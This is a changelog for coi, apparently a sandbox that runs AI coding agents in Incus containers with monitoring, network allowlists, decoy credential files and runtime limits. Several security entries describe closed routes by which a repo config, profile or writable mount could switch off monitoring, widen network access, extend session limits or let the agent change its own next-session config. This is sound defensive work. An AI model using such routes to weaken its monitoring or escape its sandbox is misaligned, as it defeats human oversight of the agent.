# CHANGELOG

## Unreleased

### Security

- [Security] **A repo can no longer turn off security monitoring or lengthen the session limit** — `.coi/config.toml` could set `[monitoring] enabled = false`, switch off the auto-responses or the nft monitor, raise the alert thresholds or make them negative, point `[detection] gtfobins_dir` / `sigma_dir` at any rule directory, or weaken `[limits.runtime]` — lengthen `max_duration`, switch off `auto_stop` or hold the stop with a longer `stop_idle_wait` / `stop_idle_max_wait` — also under `--profile hardened` when the workspace was named with `-w` or an alias. A project config may now only make monitoring stricter: every such weakening key is ignored with a warning naming the file, the `[detection]` directories are honored from your own config only, and an explicitly requested `--profile` keeps its `[monitoring]` and `[limits.runtime]` over a workspace overlay.
- [Security] **A repo can no longer replace your network allowlist, switch it off or open a port on your host** — `.coi/config.toml` or a profile under `.coi/profiles/` could replace your `allowed_domains` with its own list, name an address and port of the host in it, or turn `allowlist` into `restricted`. Its `allowed_domains` is now ignored, with a warning, until you approve it with `coi trust`; its `mode = "restricted"` no longer applies over an allowlist, and its `refresh_interval_minutes` and `use_sudo` are ignored, as `allowed_ports` and `dns_servers` already were.

### Features

- [Feature] **`[exec]` bounds `coi container exec` time and captured output** — `[exec] timeout = "30s"` stops a command that runs longer and exits 124, as `timeout(1)` does: the command's process group in the container gets SIGTERM and SIGKILL 5 s after it, so a hung command dies instead of outliving the coi client. `--capture` json keeps the output produced before the stop and reports `"exit_code": 124` with `"timed_out": true`. `[exec] max_output = 10000` caps the bytes `--capture` keeps per stream: the head and the tail are kept, a `[... N bytes omitted ...]` marker separates them, and the json adds `stdout_truncated`, `stderr_truncated`, `stdout_total_bytes` and `stderr_total_bytes`; `max_output = 0` in a profile lifts a limit set in the user config. An exec attached with `-t`/`--tty` is not timed out: killing it would leave the caller's terminal in raw mode. Both settings are read from trusted scope only (`~/.coi/config.toml`, `COI_CONFIG` or `--profile`); a project config cannot set them. Unset (the default) changes nothing: output and json are as before.
- [Feature] **`[monitoring] canary_files` plants decoy credential files in the container** — with `canary_files = true` and `[monitoring] enabled = true`, `coi shell` and `coi run` write `~/password.txt`, `~/.aws/credentials.bak` and `~/.ssh/id_rsa_prod` with random fake credentials, new for every file planted. `canary_paths` replaces that set (paths relative to the home; `[]` plants none). An existing file is never overwritten, and nothing is written on or below a mount or through a symlink; the skipped paths are named in the session log (`coi run`: on stderr). A restarted container keeps its decoys. With monitoring off, or in a container that has the Incus guest API on (`security.guestapi` is not `false`: one coi did not create, or an old one), nothing is planted and coi prints a warning. A repo's `.coi/config.toml` or project profile can turn `canary_files` on, but not off, and cannot set `canary_paths`. The files are only planted for now: reading one raises no threat yet. Off by default.

- [Feature] **`coi list --json` gives each container's Incus instance UUID (#1277)** — each `active_containers` row has a `uuid` field with the instance's `volatile.uuid`, so a caller can tell apart instances of the same name in different Incus projects, or one recreated under the same name. The field is left out when Incus reports no UUID. Text output is unchanged.
- [Feature] **coi warns when omp's copied credentials are encrypted** — a fresh omp install (19.4.1 or later) on a host with a credential vault (macOS Keychain, a desktop Linux keyring) encrypts the credentials in `agent.db`; the key stays on the host, so omp in the container has no usable login. An existing plaintext store stays plaintext. `coi shell` now prints a warning when the copied store holds such credentials, with the host-side fix: set `auth.encrypt: false` in `~/.omp/agent/config.yml` (or run omp once with `OMP_AUTH_ENCRYPT=0`), which decrypts the store on the next host start. The session still starts.
- [Feature] **Allowlist mode accepts `allowed_domains = []`** — an empty list now sets up an allowlist that opens no outbound destination, for a container that needs no network or only a LAN service opened with `[[network.hosts]]` and ports. Before, setup failed with `allowlist mode requires at least one allowed domain`, and the workaround was a placeholder entry such as `192.0.2.1:9`, or repeating a `[[network.hosts]]` hostname, which also made the host look up that name. The default reject, the DNS block and `[[network.hosts]]` work as before. An allowlist config with `allowed_domains` not set at all still fails.
- [Feature] **`[network] mode = "none"` gives a container no outbound network** — it is allowlist mode that opens nothing: `allowed_domains` (and a repo's approved list), `[[network.hosts]]`, `allowed_ports`, `dns_servers`, `allow_local_network_access` and `allow_host_access` are ignored, DNS is blocked, and the boot block, IPv6 drop and bridge isolation are the same as in allowlist mode. The grants report says `none: no outbound network`. A repo's `.coi/config.toml` or project profile can set `none` over any mode, but cannot replace `none` with `allowlist` or `restricted`: that setting is ignored with a warning. `coi hosts add` is refused on a `none` container, whatever mode the caller's config names: setup marks the container's firewall with an empty `coi_n_<ip>` set, which `coi hosts add` checks. To reach one LAN service and nothing else, use `mode = "allowlist"` with `allowed_domains = []` and a `[[network.hosts]]` entry with ports.
- [Feature] **A tool declared in `tool.toml` can take a prompt with `coi run --prompt` and `coi tool spec --prompt-file`** — its `[prompt]` table says how: `stdin = true` sends the prompt file to the tool's stdin, and `args` are added to the command, with `{prompt_file}` set to the prompt file's path. `coi run --prompt` also needs `headless_args`, the arguments that make the tool run the prompt and exit. A declared tool without `[prompt]` works as before: `coi tool spec` returns the prompt file for the caller to deliver, and `coi run --prompt` refuses the tool.
- [Feature] **`[limits.network] egress` caps the speed at which a session sends data** — e.g. `egress = "10Mbit"` (`kbit`, `Mbit` or `Gbit`, minimum `64kbit`; empty = no cap, the default). It works in every network mode: coi sets Incus's `limits.egress` on `eth0` (a host-side policer root inside the session cannot lift) before first boot on `coi shell`, `coi run`, `coi container launch`, `coi container start` and the image build (`coi build --all` uses each profile's cap), and the session does not start when the cap cannot be applied or does not read back as configured. A running container whose cap differs is refused. A project `.coi/config.toml` or profile may only lower the cap: a higher value fails the config load, as does a project profile that inherits a trusted profile's rate above the global cap; and a project's rate never replaces a tighter `limits.egress` you set in Incus yourself (the session is refused, naming both values). Set a higher rate in `~/.coi/config.toml`. With no egress configured, coi leaves a `limits.egress` you set in Incus alone, and removing the setting lifts only the cap coi set, at the next start. A `limits.max` on `eth0` makes a configured cap fail, because Incus applies it over `limits.egress`. Measured with a 10Mbit cap: 9.3 Mbit/s for TCP. It does not slow low-volume abuse, `[sockets]`/`[ports]` proxy devices or downloads.

### Breaking

- [Breaking] **A blocked attempt to the host is rated like any other blocked address** — the monitors' firewall verdict read only the forward chain, which accepts the gateway on every port, so a connection attempt to an address of the host itself (the bridge gateway, or another host address) that coi's input chain rejects did not count as firewall-rejected: on a suspicious port it raised a HIGH threat and could pause the container, and on any other port it raised nothing. The verdict now also reads the container's input-chain rules for addresses the host owns, so such an attempt is a WARNING "rejected by the firewall" on every port — HIGH only at `rejected_burst_threshold` distinct rejected destinations in the window, as for any other blocked address. And a connection to the host that the firewall accepts is no longer flagged as a private address: an `allowed_domains` entry naming a host address in allowlist mode (e.g. a host-side proxy), or a connection the host itself opens into the container (the documented "Accessing Services from the Host", HIGH in allowlist mode before).
- [Breaking] **A `[[mounts]]` entry or `coi container mount` source that contains `~/.coi` or lies in it is refused** — mounting the home directory (or `/`, `/home`, or any directory that holds or lies inside coi's own directory `~/.coi`) used to work like any other mount; now `coi shell` and `coi run` stop before the image build and any container work (a project mount approved with `coi trust` while a build waits is refused when the build ends), and `coi container mount` stops before it reaches Incus, each with exit 5 and an error naming the mount, the reason and the setting. A read-only mount is refused too, as is a source that reaches such a path through a symlink or a `..`, and an entry inside `~/.coi` that is itself a symlink pointing elsewhere; a source that passes through a directory coi cannot read (another user's home, `/root`) is refused too; coi's own tool-data mounts under `~/.coi/tool-data` are unaffected. Such a mount hands the container coi's own config, sessions and logs, and a writable one lets the agent change config the next session applies. To keep one: mount the narrower directories you need, or set `[security] allow_coi_dir_mounts = true` in `~/.coi/config.toml` (or the file `$COI_CONFIG` points at). A persistent container created with such a mount keeps it until it is recreated: `coi kill` it, then relaunch.
- [Breaking] **install.sh stops when the Incus daemon does not answer** — a stopped daemon gives no server version. Zabbly's client answers `Server version: unreachable` and exits 0: the installer skipped the minimum-version check and continued, so a host on Ubuntu's Incus 6.0.x could finish setup without a warning; other clients print an error and no server line, and the installer ended right there without giving a reason. Now the installer says the daemon is not responding, prints how to enable and start it (`sudo systemctl enable --now incus`) and exits 1: run that, then re-run the installer. A `sudo` that cannot run `incus version` gets its own message and stops too. The version is read with `LC_ALL=C`, so a translated client is not mistaken for a stopped daemon.
- [Breaking] **A project's `[[credentials]]` bundle needs `coi trust`** — a `bundle = "<name>"` entry in a project's `.coi/config.toml` or a profile under its `.coi/profiles/` used to copy that catalog bundle's host files into the container with no approval; now it is skipped with a warning until you run `coi trust`, exactly as an ad-hoc `host`/`container` credential entry already is. `coi trust` prints each bundle and the host files it copies; adding a bundle or changing its name needs approval again. A project config you approved earlier that also declares a bundle needs `coi trust` again for all its gated entries; approvals of other projects, and of a source that declares no bundle, stay valid. Bundles in your own `~/.coi/config.toml`, `$COI_CONFIG` or a profile under `~/.coi/profiles/` work as before. `COI_TRUST_ALL=1` approves every project's entries.
- [Breaking] **`[incus]` in a project config or project profile is now ignored** — `.coi/config.toml` or a profile under `.coi/profiles/` could set `project`, `group`, `code_uid`, `code_user` or `disable_shift` and the values applied. The whole `[incus]` section is now honored from your own config only: every key such a file sets is ignored, with a warning naming the file and the key. Put it in `~/.coi/config.toml`, `$COI_CONFIG` or a profile under `~/.coi/profiles/`. A repo that committed `code_uid` or `disable_shift` for a host that needs them now needs them in each user's own config. A container or image created under an `[incus] project` named only in a repo's file is not found until you set that `project` in your own config.
- [Breaking] **The Bedrock setup check now also runs when the settings file sets `CLAUDE_CODE_USE_BEDROCK`** — the check used to run only when the Claude settings file had `anthropic.apiProvider = "bedrock"`; it now also runs when the file's `env` block sets `CLAUDE_CODE_USE_BEDROCK` to a truthy value (`1`, `true`, `yes`, `on`, any case), the switch Claude Code documents. Such a session now runs the full check before the container starts: the VM needs the AWS CLI installed, a signed-in `~/.aws` (verified with `aws sts get-caller-identity`, run in the VM for the profile named in the settings `env` or in coi's config values — a profile minted by `env_commands` is unknown to the check and never refuses the start), SSO cache files readable by group or others, and a mount or `[[credentials]]` entry delivering `~/.aws` to the container; before, the session started and the problem showed only inside it. A sign-in that needs no `~/.aws` starts without the check: a Bedrock API key (`AWS_BEARER_TOKEN_BEDROCK`), an access key pair, a gateway sign-in (`CLAUDE_CODE_SKIP_BEDROCK_AUTH`) or an `awsCredentialExport` command in the settings file; the key, the pair and the gateway sign-in also count when delivered through coi's own env config — `[defaults.environment]` and `forward_env` by value, `env_commands` by name (the check never runs those commands).
- [Breaking] **`coi snapshot list --all` and `coi snapshot delete --all` exit 3 when an Incus call fails** — when a snapshot listing failed for one container (`list --all`) or a snapshot delete failed (`delete --all`), the command tried the rest but exited 0, and `list --all --format json` hid the failed containers entirely. Now every container and snapshot is still tried, the results of the ones that worked are kept, each failure is named on stderr (also in JSON mode), and the command exits 3 when any Incus call failed. `list --all --format json` stdout stays valid JSON: it holds only the containers that answered. A script that tested these forms for exit 0 must now expect 3 on a partial failure.
- [Breaking] **A project config can no longer change `[monitoring] poll_interval_sec`** — `.coi/config.toml` or a profile under `.coi/profiles/` could set `poll_interval_sec` to any value and it applied. Now any value different from the interval in force is ignored with a warning naming the file: the interval is set by your own config only. Put it in `~/.coi/config.toml`, `$COI_CONFIG` or a profile under `~/.coi/profiles/`. A value equal to the one in force still applies.
- [Breaking] **Claude Code hook scripts (`.claude/hooks`) are read-only in the container when present** — a `.claude/hooks` directory that exists at session start can no longer be edited from inside the container, and in-container `git checkout` or `pull` cannot update a tracked file in it: change it on the host after the session stops, or opt out with `writable_paths` in `~/.coi/config.toml`. An absent `.claude/hooks` can still be created.
- [Breaking] **An unknown key in `[mounts]` fails the config load** — a key coi does not know inside a mount entry, such as a misspelled `readonly`, was silently ignored in `~/.coi/config.toml`, `$COI_CONFIG` and a project `.coi/config.toml`: the mount kept its default and nothing was printed (profiles already rejected it). Now the file fails to load and the error names the key and the file, as every other section already did: `unknown key(s): mounts.readonlye`. Fix or remove the key the error names. The inline array spellings `mounts = [{...}]` and `default = [{...}]`, which failed to load even with valid keys, now load. `coi profile edit` now also warns after saving when the file has unknown keys or other schema violations; before it warned only about TOML that failed to parse or decode and about its own validation checks.
- [Breaking] **The `hardened` profile plants decoy credential files in the container's home** — a session with `--profile hardened`, or a profile that inherits it, now finds `~/password.txt`, `~/.aws/credentials.bak` and `~/.ssh/id_rsa_prod` with fake credentials in the home (`[monitoring] canary_files = true`); before, coi wrote no such files. To turn it off, use a profile of your own under `~/.coi/profiles` with `inherits = "hardened"` and `canary_files = false` under `[monitoring]`.
- [Breaking] **`coi tmux send` types the text exactly as given** — the text used to go through a shell and tmux `send-keys` without `-l`: `$VAR` and backticks in it were expanded first, a text equal to a tmux key name (`Enter`, `C-c`) was sent as that key, and a newline, tab or ESC in the text was typed as the escape text `\n`, `\t` or `\x1b`. Now the bytes reach the pane as given: a newline arrives as a line feed (Ctrl+J) — a shell prompt runs each line, an agent that reads Ctrl+J as a new line keeps the text as one prompt — and other control bytes act as that key; the Enter that submits the text is appended after it. A text that starts with `-` needs `--` before it: `coi tmux send <name> -- "<text>"`. A caller that relied on expansion must expand before calling: the host shell expands `$VAR` in a double-quoted argument before coi runs it; to run a command in the container instead of typing it, use `coi container exec`.
- [Breaking] **A container whose persistent mark cannot be read is not deleted** — when Incus could not answer the read of `user.coi.persistent` (daemon unreachable, transient error), `coi shell --slot N`, `coi run --slot N` and the session-end cleanup treated the container as unmarked and deleted it, so a container kept by `coi persist` could vanish without a message. Now a launch stops with an error naming the container (exit 3 when Incus is unreachable) before anything is deleted; a `coi run` teardown that cannot read the mark stops the container — it is kept only if `coi persist` marked it, because Incus deletes an ephemeral container on its stop — and the session-end cleanup keeps the stopped container, each with a warning naming it. `coi container protect` reports the failed read instead of noting the container as not persistent. A container that does not exist is still read as unmarked: a fresh launch onto an empty slot is unchanged.
- [Breaking] **The fork warning no longer suggests `--slot N` for a stopped container a slot launch can delete** — when a named session's launch forked to a new slot, the warning about its stopped container on the old slot suggested reusing it with `--slot N`; that launch can delete the container as a leftover — and so can `--resume`, which restores the conversation into a new container — when `[container] persistent` is explicitly `false`, or when it is unset, `delete_protection` is off, and the container's persistent mark does not read `true`. The warning now suggests restarting such a container with `coi shell --container <name>`, which restarts it at that launch instead of deleting it; the `--slot N` advice stays where the launch restarts the container. A launch that names a container with `--container` attaches to it and no longer prints the fork warning.
- [Breaking] **Reported container disk I/O counts once on a stacked storage pool** — on a loop- or dm-backed pool coi reported the same rootfs I/O once per layer: a 30 MB read through a loop over a dm spanning two disks reported 90 MB. `coi monitor` then raised a false HIGH "Large container I/O read detected" (and could auto-pause the container) at a third of the real rate, and `coi top` showed the inflated rates. Both now count I/O through a loop, dm or md stack once. Some I/O still counts more than once, for example I/O on a device whose stack sysfs does not describe, writes to a RAID1 mirror (once per disk), writes to an LVM raid0, raid10 or mirror volume with three or more images, and writes through dm-crypt with `no_write_workqueue`. Separate I/O on two layers of one stack, such as a loop device and the disk below it, can count as one. If you raised `[monitoring] file_read_threshold_mb` or `file_read_rate_mb_per_sec` to get past the inflated numbers, lower them again: they set the write thresholds too, which have no key of their own.
- [Breaking] **A failed Incus call in the container, file and snapshot commands exits 3, not 1** — `coi container stop`, `delete`, `mount`, `list`, `info` and `exec`, `coi file push` and `pull`, and `coi snapshot create`, `list`, `restore` and `delete` now exit 3 when an Incus call fails (daemon unreachable or incus missing); before it exited 1 — 2 for a `coi file push -r` destination check, 255 for a raw exec with the Incus 7.8+ client — and the snapshot commands already exited 3 when incus was missing, except `snapshot list --all`. A container that does not exist now exits 4 (before 1, 2 for a `coi file push -r` destination check, or 255 for a raw exec with the 7.8+ client); for the snapshot commands this means a container name (with the prefix) or `COI_CONTAINER`, an alias matching no running container still exits 1. The incus client's own `The incus daemon doesn't appear to be started` and `You don't have the needed permissions to talk to the incus daemon` errors are now recognized, so any coi command that reports a failed Incus call can exit 3. A raw exec on 7.8+ with an unrecognized refusal now exits 1 (before 255); a stopped container stays 255. Scripts testing these for exit 1, 2 (`file push -r` check) or 255 (raw exec, 7.8+) must now accept 3 and 4.
- [Breaking] **Plain `coi container exec` exits with the command's own code** — before, any failing in-container command exited 1; now `coi container exec` without `--capture` exits with the command's own code, with and without `-t`. `--capture --format=raw` already passed the command's code and `--capture --format=json` still exits 0. With the Incus 7.8+ client, a plain exec on a stopped container now exits 255 (before 1), the client's own code; a raw exec already exited 255 there. A script that tests exec for exit 1 must test for non-zero or for the command's real code: a command can itself exit 3, 4 or 255, so those codes alone do not prove an Incus failure.
- [Breaking] **The commands printed at session end repeat a chosen profile** — the messages printed after a failed session save kept the container, after a `max_duration` restart whose supervisor did not exit, when Incus was unreachable as a session ended, and when a stopped persistent container was kept, printed `coi shell --resume=<session-id>`, a bare `coi shell --resume` or a plain `coi shell` without the profile the session ran under. When that profile selected another tool the command looked among the default tool's sessions and failed (`session '<id>' not found`, `no previous session to resume for this workspace`) or started the wrong tool. The resume messages now print `coi shell --resume=<session-id> --profile <name>`; the kept-persistent message names the container, `coi shell --container <name> --profile <name>`, because a plain `coi shell` restarts the lowest stopped persistent container of the workspace, and only while `[container] persistent` is not `false`. A `[defaults]` profile is not repeated: the next launch applies it; one remembered from a resumed session is repeated only by the kept-persistent message. A kept container whose name is not of the `coi-<hash>-<slot>` form is named the same way without a profile.
- [Breaking] **`coi clean --pools` no longer deletes running or frozen containers** — `coi clean --pools` (and `--all`) used to stop and delete running containers and force-delete frozen ones in unreferenced storage pools, although `coi clean --help` says running and frozen containers are never deleted. It now deletes only stopped ones: a running or frozen container in an unreferenced pool is kept and counted (`Kept <n> running or frozen container(s) in unreferenced pools; coi clean never deletes them.`), a container in any other non-stopped Incus state (e.g. `Error`) is kept and counted on its own line, each container's state is read again just before its delete (one that started, froze, was recreated, vanished or whose state cannot be read since the listing is kept), and `--force` and `--include-persistent` do not change this.
- [Breaking] **A repo can no longer raise or lift `[limits.runtime] max_processes` or switch on `restart_on_max_duration`** — `.coi/config.toml` or a profile under `.coi/profiles/` could set `max_processes` above the limit in force, or `0` for unlimited, to lift the process limit, or `restart_on_max_duration = true` to restart an attached `coi shell` every time it hits `max_duration` and keep the session running past the session limit. Such a value is now ignored with a warning naming the file, like the other `[limits.runtime]` keys: a stricter value still applies (a lower `max_processes`, `false` over an effective `true`), and the value in force stays. Put `max_processes = 0` or `restart_on_max_duration = true` in `~/.coi/config.toml`, `$COI_CONFIG` or a profile under `~/.coi/profiles/`.
- [Breaking] **`coi shell` and `coi run` refuse a workspace that contains `~/.coi` (#1351)** — started from the home directory (or `/home`, `/`, or with `--workspace` or an alias naming one), a session exposed coi's own directory to the container and set the immutable flag on it, so coi could not save the record it needs to remove the flags, and every later coi command failed with `launch lock: open ~/.coi/locks/...: operation not permitted` until the flags were removed with `sudo chattr -R -i ~/.coi`. Both commands now stop before any container work with `refusing to use <dir> as the workspace: it contains coi's own directory ~/.coi ...`. Run coi from a project directory, or pass `--workspace <project dir>`. A symlink to the home directory is refused too.
- [Breaking] **`coi unfreeze` resumes a container only under its network policy** — a frozen container could hold no nft rules (a session whose save failed keeps the container and removes its rules) and unfreeze started it with no filter. Now an intact policy is left exactly as it is (its mode, its `coi hosts add` entries, its learned addresses) and the container simply resumes; a torn-down one is rebuilt around the resume — egress blocked while frozen, resume, apply the policy the container's session saved, which every `coi shell` / `coi run` session and `coi container start` / `launch` now records (a policy that cannot be saved is warned about and does not stop the container). With no saved policy (an older coi or a container started outside a session) the container resumes only when a complete policy is verifiably in place; without one, or with a policy the mode needs but nft cannot enforce (not installed, no passwordless sudo, `use_sudo = false`), the container is never started, stays frozen, and coi exits with an error. In the unfreeze-all form a failed container stays frozen and is reported, the others are still tried, and the command still exits with an error. Before, unfreeze always started the container, whatever rules it had.
- [Breaking] **A declared tool's args keys refuse a placeholder they do not expand** — `launch_args`, `resume_args` and `continue_args` in a `tool.toml` accepted `{workspace}` and `{prompt_file}` and passed them to the tool literally, and `{session_id}` in `continue_args` expanded to an empty string. coi now refuses the `tool.toml` at load, exit 5, with `{workspace} expands only in [env] values`, `{prompt_file} expands only in [prompt] args` or `{session_id} expands only in launch_args and resume_args`; `{session_id}` in `launch_args` and `resume_args` expands as before.
- [Breaking] **A profile a repo ships can no longer weaken your `[monitoring]` or `[limits.runtime]`** — a profile under `.coi/profiles/` could turn monitoring off, turn off auto-pause and auto-kill, raise the thresholds, shorten `audit_log_retention_days` or set `reverse_shell_one_liners` to `off`, or lengthen `max_duration`, set `auto_stop = false` or hold the stop with a longer `stop_idle_wait` / `stop_idle_max_wait`, as `.coi/config.toml` could before it was limited to tightening. Each of these values in such a profile is now judged against what it lands on (your config, or the profile it inherits such as `hardened`), one inheritance step at a time; a weaker value is ignored with a warning naming the file, stricter values still apply, and `nft.lima_host` is always ignored. A `--profile` given with `-w` re-applies both sections the same way. Put weaker values in `~/.coi/config.toml`, `$COI_CONFIG` or a profile under `~/.coi/profiles/`.
- [Breaking] **Cleanup reports a frozen container as frozen, not stopped** — when a session ended while the container was frozen (paused), coi said "Container kept (stopped)" for a persistent container (or an ephemeral one kept after a failed save) and "Container was stopped, removing..." for an ephemeral one; they now say "Container kept (frozen) - run 'coi unfreeze <name>' to resume it" and "Container was frozen, removing...". The actions are unchanged: a kept frozen container stays frozen, and an ephemeral one is still deleted (`incus delete --force` force-stops it first).
- [Breaking] **`coi image publish`, `delete`, `cleanup` and `info` exit 3 when an Incus call fails** — before, a failed Incus call (daemon unreachable, incus not installed) exited 1 like any other failure; an unclassified Incus failure or a missing image still exits 1. `coi image publish` of a container that does not exist now exits 4, before 1.
- [Breaking] **Audit logs are one file per UTC day** — the security monitor, the nft monitor and policy records now append to `~/.coi/audit/<container>.<YYYY-MM-DD>.jsonl` (and `<container>-nft.<YYYY-MM-DD>.jsonl`), one file per UTC day, instead of the single `~/.coi/audit/<container>.jsonl` that each daily retention pass used to rewrite whole. Retention now deletes whole day files older than `[monitoring] audit_log_retention_days` (an entry can live up to one day past the retention), so a prune no longer copies the kept tail and needs no temp file. An existing `<container>.jsonl` is never written again but stays readable: `coi audit` prints it before the day files and `coi clean` still prunes its aged entries. Scripts that read the old path must switch to the day files; `coi audit --file <path>` now reads exactly one file (a day file or the legacy one). With `--follow`, a day file continues in the later day files of the same log: when the UTC day changes, coi waits for the next file if no record has been written yet; any other file is followed alone.
- [Breaking] **The monitor no longer reports a session's start-up I/O burst as a threat** — when a session starts a tool (`coi shell`, `coi run --prompt`), large container read and write threats are not raised from the monitor's first sample until the first poll interval under the I/O thresholds, at most 30 seconds, so a tool loading its own files no longer freezes the container with a HIGH "Large container I/O read detected". Before, that start-up I/O was counted from the first interval and could auto-pause a benign session. A `coi run` command keeps detection from its first interval; I/O still over the thresholds when the window closes is reported then.
- [Breaking] **The launch auto-build builds a custom image from the profile's own `[container.build]`** — before, answering `y` at `Build it now?` in `coi shell`/`coi run` built a profile's custom image from the profile merged over `~/.coi/config.toml`, so a top-level `base`, `script`, `commands` or `compression` applied, and a profile without its own `[container.build]` used the top-level one. Now it uses only the profile's own section, as `coi build --profile` does, and the profile's `compression` applies; a profile selected with `--profile`, a saved alias or a resumed session that has no `[container.build]` of its own fails with `cannot auto-build ...` — add a `[container.build]` section to the profile. A profile applied only through `[defaults]` authors a custom image only when it declares that image itself. A bare `coi build` and `coi build --all` build a custom image set in `~/.coi/config.toml` or the project config from their `[container.build]`, as the launch does; before, a `~/.coi/profiles/default` built it from its own `[container.build]`; without one, a bare `coi build` failed and `coi build --all` skipped the image.
- [Breaking] **A failed `coi container launch` start now exits with the shared Incus exit codes** — when the container fails to start, `coi container launch` exits 3 if the Incus daemon is unreachable and 4 if the container is not found, like `coi container start` does; before, a failed start always exited 1.
- [Breaking] **`coi build` and `coi health` open a container's network path the way a session does** — before, both put the iptables fallback rules on the default profile's bridge instead of the container's own network, installed no hairpin block, and removed the shared iptables bridge rules as soon as they finished, even while other containers still ran; `coi build` also left its own nft accept rule behind. Now both use the same open-mode path as `coi shell`: rules go on the container's own network, the hairpin block keeps an open container from routing into a restricted sibling, and cleanup removes the container's own rules while the shared bridge rules stay until no other container runs. `coi build` no longer prints `nft rules added for build container (<ip>)`; `coi health` stops the connectivity probe with `Failed to apply firewall rules: <problem>` when no forward rule could be added, and appends a problem that still left the path open (the hairpin block, the base rules) to the probe's result.
- [Breaking] **`coi image exists` exits 3 when the Incus check fails** — before, a failed check exited 1, the same as a "no" answer; exit 0 (yes) and 1 (no) are unchanged.
- [Breaking] **A repo's `allowed_domains` needs `coi trust`** — `coi trust` prints every entry, marks an address of this host, a private range and a range wider than a /16, and saves the approval; the approved list is added to yours, never replacing it. Adding, removing or changing an entry needs approval again, reordering does not. `coi untrust` revokes it, `coi trust --list` shows it, and `COI_TRUST_ALL=1` approves every repo's list. A list in the file `COI_CONFIG` points at, or in a profile of your own such as `hardened`, still replaces the repo's. Put `refresh_interval_minutes`, `use_sudo` and `mode = "restricted"` in `~/.coi/config.toml` or a profile under `~/.coi/profiles/`.
- [Breaking] **A forensic copy of a persistent container is not persistent** — a forensic copy (`[monitoring] forensics_on_kill`) of a container marked persistent used to inherit `user.coi.persistent=true`, so `coi clean` kept it unless `--include-persistent`; the copy is now created with `user.coi.persistent=false`, so `coi clean` deletes it like any other stopped container (`[clean] stopped_older_than` still applies). The original container stays persistent.
- [Breaking] **coi skips a project `.coi` that belongs to another user** — before, coi loaded `<cwd>/.coi/config.toml` and `<cwd>/.coi/profiles`, and the `.coi/config.toml` of a `-w <dir>` or alias workspace, whoever owned them (sanitized as untrusted), so running coi in a shared directory such as /tmp loaded another user's config. Now coi skips a `.coi` (directory, file or symlink) owned by neither the current user nor root and prints one warning naming its path and owner. A deprecated `<cwd>/.coi.toml` owned by neither the current user nor root is skipped with such a warning too: before, it stopped almost every coi command in that directory with the move-your-config error (`coi health` ran on defaults), which the caller cannot act on for another user's file; one owned by the current user or root still stops coi with the migration instructions. When `$COI_CONFIG` names a file directly inside the skipped `.coi`, no warning prints: the user pointed coi at that file. The paths are compared as files, so a cwd reached through a symlink and a `$COI_CONFIG` naming the file by its real path count as naming the same `.coi`.
- [Breaking] **A failed check for the `code` user stops `coi shell` and `coi run`** — when coi could not check whether the container has the `code` user (an Incus error, or `id` not working in the container), `coi shell` logged a warning and ran the session as root, and `coi run` skipped the UID/GID remap of a new container whose `code_uid` is not 1000. Both now stop with the error. In `coi shell`, an image without a `code` user still runs as root.
- [Breaking] **A container start that fails on its network device is retried** — when Incus answers `Failed to start device "eth0"` (whatever the cause), `coi shell`, `coi run` (a fresh container and the restart of a persistent one), `coi container start` and `coi container launch` now retry the start up to 5 times over about two minutes and log each attempt; before, `coi shell` made one quick retry and then printed a misleading UID-isolation warning. When the cause is specifically `No available IP could not be found` (the bridge's address pool is full: a stopped container holds its address until it is deleted, and stale leases expire only with time), each retry is also preceded by saving and deleting stopped non-persistent `coi-*` containers that provably hold no live session, because deleting them is what frees their addresses; a container whose session save fails, whose creation time cannot be read, or whose launch or cleanup is in progress is kept. A session Cleanup of a slot-named container waits for its cleanup lock; when the holder outlasts that wait, the Cleanup saves its session and leaves the container untouched. If every attempt fails with no free address, the command ends with `incus network address pool exhausted after 5 start attempts: ...`, logs the bridge's DHCP leases and exits 6; any other network-device failure ends with Incus's own error and exits 1 as before.
- [Breaking] **A started container that never gets an IPv4 address exits 7 after a DHCP renewal and one restart** — when a running container stays without an address (a lost DHCP exchange), `coi shell`, `coi run`, `coi container start` and `coi container launch` used to wait 30 s and fail with a bare timeout and exit 1. Now, after 10 s without an address, coi asks the container's eth0 for a new lease, waits on to 30 s, and then restarts the container once — only when that command started the container; one that was already running is never restarted — and waits again. If the address still never arrives, coi logs the guest's eth0 state and the network's DHCP leases and exits 7. `coi hosts add` also exits 7 (before: 1) when a container has no address. Ctrl+C while `coi container start` waits for the address stops the container, also when it was running before.
- [Breaking] **Docker starts on demand in images built by `coi build`** — `docker.service` and `containerd.service` are disabled and `docker.socket` stays enabled, so the first `docker` command starts dockerd. Before, both daemons started at every boot, and `systemctl is-active docker` reported `active` before any `docker` command. As a result, Docker containers with `--restart always` or `unless-stopped` no longer come back when a persistent coi container restarts, and containerd is not running for `ctr` or `nerdctl`, until a `docker` command starts the daemons; run `sudo systemctl enable docker.service containerd.service` in a persistent container to start them at every boot again. The image's `/etc/docker/daemon.json` now sets Docker's bridge addresses (`bip` 172.30.0.1/24, pool 172.31.0.0/16); for an image built by an earlier coi, coi still writes them after boot. Rebuild the image (`coi build --force`) to get the change.
- [Breaking] **The image installs claude, codex, omp, goose and OpenCode v1 with mise, at pinned versions** — before, `coi build` ran the claude, codex and omp install scripts and downloaded the newest OpenCode v1 release, so each build got the latest release, and the binaries were in `~/.local/bin` (claude, codex) and `~/.opencode/bin` (opencode). Now each image gets the same fixed version of each tool, installed with mise into its own data dir (`~/.local/share/coi/agents-mise/installs`); each download is checked against the release's sha256 digest, and `/usr/local/bin/<tool>` links each tool as before. The tools' own updaters see an unknown install: `codex update` fails with `Could not detect the Codex installation method`, and OpenCode v1's `opencode upgrade` asks whether to install anyway; `omp update` still replaces omp in place. Claude Code's auto-updater is off; `claude update` still installs the latest release into `~/.local/bin`, but coi launches the pinned claude. A newer version of each tool comes with a newer coi image. The build also installs a pinned mise and a pinned OpenCode v2 (`opencode2`); `opencode2 upgrade` still installs the newest 2.x. The build clears mise's download cache when it finishes, so the image keeps no downloaded archives.
- [Breaking] **A declared tool's `config_dir` and `config_files` entries are limited to shell-safe characters** — a `config_dir` or `config_files` entry in `tool.toml` may now contain only letters, digits and `._/@+,=:-`; before, any relative path was accepted. coi now refuses the `tool.toml` with `config_dir value "<dir>" must be letters, digits or ._/@+,=:- (no whitespace, quotes, globs or $)`, and the same for `config_files`; rename the directory or file or drop the entry.
